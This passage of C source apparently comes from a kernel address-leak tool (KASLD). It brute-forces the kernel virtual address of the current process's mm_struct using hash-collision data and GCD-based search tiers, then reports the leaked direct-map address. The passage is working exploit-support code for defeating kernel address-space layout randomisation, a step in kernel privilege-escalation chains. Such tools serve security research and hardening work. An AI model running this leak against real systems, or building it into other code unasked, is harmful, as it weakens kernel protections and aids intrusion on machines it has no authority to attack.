  if (phys_mem == 0)
    phys_mem = 16UL * GB;
  kasld_info("physical memory: %lu MiB", phys_mem / MB);

  unsigned long mm_size = detect_mm_struct_size();
  unsigned long result = 0;

  if (mm_size) {
    /* Known size: single search pass. */
    kasld_info("searching with mm_struct size %lu ...", mm_size);
    result =
        brute_force_mm(collisions, num_collisions, hashsize, mm_size, phys_mem);
  } else {
    /* Unknown size: search in GCD-based tiers.
     *
     * All valid mm addresses lie at multiples of gcd(slab_size, 4096).
     * Searching at the minimum GCD of a size group covers all sizes
     * in that group simultaneously, avoiding redundant sequential passes.
     *
     * Tier 1 (step=128): sizes 1024, 1152, 1280, 1536.
     * Tier 2 (step=64):  sizes 1088, 1216, 1344, 1408, 1472. */
    kasld_info("tier 1: step=128 (covers sizes "
               "1024, 1152, 1280, 1536) ...");
    result =
        brute_force_mm(collisions, num_collisions, hashsize, 128, phys_mem);

    if (!result) {
      kasld_info("tier 2: step=64 (covers sizes "
                 "1088, 1216, 1344, 1408, 1472) ...");
      result =
          brute_force_mm(collisions, num_collisions, hashsize, 64, phys_mem);
    }
  }

  cleanup_pileup();

  if (!result) {
    kasld_err("brute-force failed to find "
              "mm_struct address");
    return kasld_disp_inconclusive(
        "brute-force did not find the mm_struct address");
  }

  /* The brute-forced address is the current task's mm_struct, allocated
   * via kmalloc and thus living in the kernel direct-map region. */
  kasld_found("leaked mm_struct address: %lx", result);
  kasld_result_sample(KASLD_TYPE_VIRT, REGION_DIRECTMAP, result, "mm_struct",
                      CONF_TIMING);
  return 0;
}
